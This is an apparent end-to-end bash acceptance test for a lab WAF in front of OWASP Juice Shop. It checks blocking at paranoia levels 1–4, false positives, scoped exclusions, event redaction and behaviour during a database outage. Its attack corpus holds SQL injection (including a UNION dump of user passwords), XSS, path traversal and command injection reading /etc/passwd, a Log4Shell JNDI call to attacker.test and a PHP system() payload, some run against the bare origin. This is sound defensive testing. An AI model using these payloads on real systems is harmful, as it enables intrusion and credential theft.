#!/usr/bin/env bash
# shellcheck disable=SC2053  # "want" values are intentional glob patterns.
# Phase 2 acceptance (lab, WAF host, run in deploy/ of a lab installation with the lab sites applied).
#   bash ../tests/phase2/e2e.sh
# 1. Juice Shop attack corpus through the WAF (and proof that key exploits work without it)
# 2. False-positive baseline on a legitimate Juice Shop corpus, and attack detection, at PL1-PL4
# 3. Scoped exclusion fixes a known PL2 false positive without opening the attack
# 4. Security events stored, attributed and redacted
# 5. Data plane unaffected while PostgreSQL / the ingestor are down; events delivered afterwards
set -uo pipefail
shopt -s extglob
export COMPOSE_PROJECT_NAME=${COMPOSE_PROJECT_NAME:-wafteledata} COMPOSE_BAKE=false
P=$COMPOSE_PROJECT_NAME
dc() { docker compose -f compose.yaml -f lab/compose.lab.yaml "$@"; }
pass=0; fail=0
ok()  { echo "PASS $*"; pass=$((pass+1)); }
bad() { echo "FAIL $*"; fail=$((fail+1)); }
check() { local desc=$1 got=$2 want=$3; if [[ "$got" == $want ]]; then ok "$desc -> $got"; else bad "$desc -> got '$got' want '$want'"; fi; }
CURL=curlimages/curl:8.11.1
# req <via|direct> <method> <path> [json-body] [extra curl args...] -> HTTP status
req() {
  local mode=$1 method=$2 path=$3 body=${4:-}; shift 4 2>/dev/null || shift $#
  local net url args=(-s -o /dev/null -w '%{http_code}' -m 20 -X "$method")
  if [ "$mode" = via ]; then
    net=${P}_edge; url="https://juice.lab.test$path"; args+=(-k --resolve juice.lab.test:443:10.231.250.10)
  else
    net=${P}_origin; url="http://juice-shop:3000$path"
  fi
  [ -n "$body" ] && args+=(-H 'Content-Type: application/json' --data-raw "$body")
  docker run --rm --network "$net" "$CURL" "${args[@]}" "$@" "$url"
}
sql() { docker exec -i "${P}-postgres-1" psql -U postgres -d waf -At -v ON_ERROR_STOP=1 -c "SET app.org_id='00000000-0000-0000-0000-000000000001'" -c "$1" | tail -1; }
agent_current() { docker exec "${P}-waf-agent-1" /usr/local/bin/waf-agent status | sed -n 's/^current=\([^ ]*\).*/\1/p'; }
publish_pl() { # publish the lab sites with juice at paranoia level $1 (and optional exclusions JSON $2)
  local pl=$1 excl=${2:-[]} before; before=$(agent_current)
  python3 - "$pl" "$excl" > /tmp/sites-pl.json <<'EOF'
import json, sys
c = json.load(open("lab/sites.json"))
for s in c["sites"]:
    if s["name"] == "juice":
        s["paranoia_level"] = int(sys.argv[1])
        s["exclusions"] = json.loads(sys.argv[2])
print(json.dumps(c))
EOF
  sleep 1; bash scripts/publish-bundle.sh /tmp/sites-pl.json ../rules/custom lab/pebble-minica.pem >/dev/null 2>&1
  for _ in $(seq 60); do [ "$(agent_current)" != "$before" ] && return 0; sleep 2; done
  return 1
}

ATTACKS=(
  "login-sqli|POST|/rest/user/login|{\"email\":\"' OR 1=1--\",\"password\":\"x\"}"
  "search-union-sqli|GET|/rest/products/search?q=qwert%27))%20UNION%20SELECT%20id,email,password,%274%27,%275%27,%276%27,%277%27,%278%27,%279%27%20FROM%20Users--|"
  "search-xss|GET|/rest/products/search?q=%3Ciframe%20src%3D%22javascript:alert(%60xss%60)%22%3E|"
  "feedback-stored-xss|POST|/api/Feedbacks|{\"comment\":\"<script>alert(1)</script>\",\"rating\":1}"
  "null-byte-ftp|GET|/ftp/package.json.bak%2500.md|"
  "path-traversal|GET|/ftp/..%2f..%2f..%2fetc%2fpasswd|"
  "cmd-injection|GET|/rest/products/search?q=apple%3Bcat%20/etc/passwd|"
  "log4shell-json|POST|/api/Feedbacks|{\"comment\":\"\${jndi:ldap://attacker.test/a}\",\"rating\":1}"
  "php-injection|GET|/rest/products/search?q=%3C%3Fphp%20system(%24_GET%5B%27c%27%5D)%3B%20%3F%3E|"
)
LEGIT=(
  "home|GET|/|"
  "search-apple|GET|/rest/products/search?q=apple|"
  "search-phrase|GET|/rest/products/search?q=orange%20juice%20500ml|"
  "search-red-shoes|GET|/rest/products/search?q=red%20shoes%20size%2042|"
  "search-apostrophe|GET|/rest/products/search?q=O%27Brien%27s%20apple%20pie|"
  "search-select-word|GET|/rest/products/search?q=select%20the%20best%20apples|"
  "product|GET|/api/Products/1|"
  "languages|GET|/rest/languages|"
  "app-config|GET|/rest/admin/application-configuration|"
  "reviews|GET|/rest/products/1/reviews|"
  "quantities|GET|/api/Quantitys|"
  "register|POST|/api/Users|{\"email\":\"fp-USER@juice-sh.op\",\"password\":\"Str0ng!Passw0rd\",\"passwordRepeat\":\"Str0ng!Passw0rd\",\"securityQuestion\":{\"id\":1,\"question\":\"Your eldest siblings middle name?\"},\"securityAnswer\":\"Maria\"}"
  "login|POST|/rest/user/login|{\"email\":\"fp-USER@juice-sh.op\",\"password\":\"Str0ng!Passw0rd\"}"
  "review-text|PUT|/rest/products/1/reviews|{\"message\":\"Great juice! Tastes like apples & oranges :) Would buy again, 10/10.\",\"author\":\"fp-USER@juice-sh.op\"}"
  "feedback-text|POST|/api/Feedbacks|{\"comment\":\"Fast delivery, nice packaging. Will order again next week!\",\"rating\":5}"
)

# 1. Exploits work against the bare origin (proof the corpus is real), blocked through the WAF.
check "without WAF: login SQLi logs in (exploit works)" "$(req direct POST /rest/user/login "{\"email\":\"' OR 1=1--\",\"password\":\"x\"}")" "200"
check "without WAF: UNION SQLi reaches the database (200 data or 500 SQL error)" "$(req direct GET "/rest/products/search?q=qwert%27))%20UNION%20SELECT%20id,email,password,%274%27,%275%27,%276%27,%277%27,%278%27,%279%27%20FROM%20Users--" "")" "@(200|500)"

echo "== paranoia level sweep (juice.lab.test, blocking) =="
printf '%s\n' "pl,legit_total,legit_403,attacks_total,attacks_blocked,fp_ids,missed_ids" > /tmp/pl-sweep.csv
for pl in 1 2 3 4; do
  publish_pl "$pl" || bad "PL$pl bundle not applied"
  fp=0; fps=""; blocked=0; missed=""
  run=$RANDOM$RANDOM
  for l in "${LEGIT[@]}"; do
    IFS='|' read -r name method path body <<< "$l"; body=${body//USER/$pl-$run}
    code=$(req via "$method" "$path" "$body")
    [ "$code" = 403 ] && { fp=$((fp+1)); fps="$fps $name"; }
  done
  for a in "${ATTACKS[@]}"; do
    IFS='|' read -r name method path body <<< "$a"
    code=$(req via "$method" "$path" "$body")
    if [[ "$code" == @(403|400) ]]; then blocked=$((blocked+1)); else missed="$missed $name($code)"; fi
  done
  echo "PL$pl: legit 403=$fp/${#LEGIT[@]} [${fps# }]  attacks denied=$blocked/${#ATTACKS[@]} [missed:${missed# }]"
  echo "$pl,${#LEGIT[@]},$fp,${#ATTACKS[@]},$blocked,${fps# },${missed# }" >> /tmp/pl-sweep.csv
  if [ "$pl" = 1 ]; then
    check "PL1: no false positives on the legitimate corpus" "$fp" "0"
    check "PL1: all attacks denied" "$blocked/${#ATTACKS[@]}" "${#ATTACKS[@]}/${#ATTACKS[@]}"
  fi
done

# 3. Scoped exclusion: the PL2 false positive on a plain search (L-009) fixed for that parameter and path only.
publish_pl 2 '[{"rule_id":932236,"target":"ARGS:q","path_prefix":"/rest/products/search","note":"L-009 plain search words, phase 2 demo"}]' || bad "exclusion bundle not applied"
check "PL2 + exclusion: plain search passes" "$(req via GET '/rest/products/search?q=red%20shoes%20size%2042' '')" "@(200|304)"
check "PL2 + exclusion: SQLi in the same parameter still blocked" "$(req via GET '/rest/products/search?q=1%27%20UNION%20SELECT%20password%20FROM%20Users--' '')" "403"
check "PL2 + exclusion: same rule still active on other paths" "$(req via GET '/api/Products?q=red%20shoes%20size%2042' '')" "403"
publish_pl 1 || bad "PL1 bundle not restored"

# 4. Events: stored, attributed, redacted.
marker="SuperSecret$RANDOM$RANDOM"
req via GET "/rest/products/search?password=$marker&q=%3Cscript%3Ealert(1)%3C/script%3E" "" -H "Authorization: Bearer tok-$marker" -H "Cookie: session=$marker" >/dev/null
sleep 6
check "events stored for juice (attacks above)" "$(sql "SELECT count(*) > 0 FROM security_events WHERE site_name='juice' AND action='blocked'")" "t"
check "event attributed to site, host and category" "$(sql "SELECT site_name||'/'||host||'/'||category FROM security_events WHERE uri LIKE '%password=[REDACTED]%' ORDER BY ts DESC LIMIT 1")" "juice/juice.lab.test/xss"
check "no secret value anywhere in stored events" "$(sql "SELECT count(*) FROM security_events WHERE security_events::text LIKE '%$marker%'")" "0"
check "categories recorded" "$(sql "SELECT string_agg(DISTINCT category, ',' ORDER BY category) FROM security_events WHERE site_name='juice' AND category<>''")" "*sqli*"

# 5. Control plane down: protection and service continue, events are kept and delivered later.
before=$(sql "SELECT count(*) FROM security_events")
dc stop postgres ingestor >/dev/null 2>&1
check "DB+ingestor down: attack still blocked" "$(req via GET '/rest/products/search?q=1%27%20UNION%20SELECT%20password%20FROM%20Users--' '')" "403"
check "DB+ingestor down: legitimate request served" "$(req via GET '/rest/products/search?q=apple' '')" "200"
check "DB+ingestor down: proxy healthy" "$(docker inspect -f '{{.State.Health.Status}}' "${P}-waf-proxy-1")" "healthy"
sleep 4
check "events spooled while the DB is down" "$(docker run --rm -v "${P}_spool:/s:ro" alpine:3.24 sh -c 'ls /s/*.ndjson 2>/dev/null | wc -l')" "@([1-9]*)"
dc start postgres >/dev/null 2>&1; sleep 5; dc start ingestor >/dev/null 2>&1
for _ in $(seq 30); do [ "$(sql "SELECT count(*) FROM security_events")" -gt "$before" ] 2>/dev/null && break; sleep 2; done
check "spooled events delivered after recovery" "$(sql "SELECT count(*) FROM security_events WHERE ts > now() - interval '2 minutes' AND uri LIKE '%UNION%SELECT%password%'")" "@([1-9]*)"
check "spool drained" "$(docker run --rm -v "${P}_spool:/s:ro" alpine:3.24 sh -c 'ls /s/*.ndjson 2>/dev/null | wc -l')" "0"

echo "TOTAL: PASS=$pass FAIL=$fail"
[ "$fail" -eq 0 ]
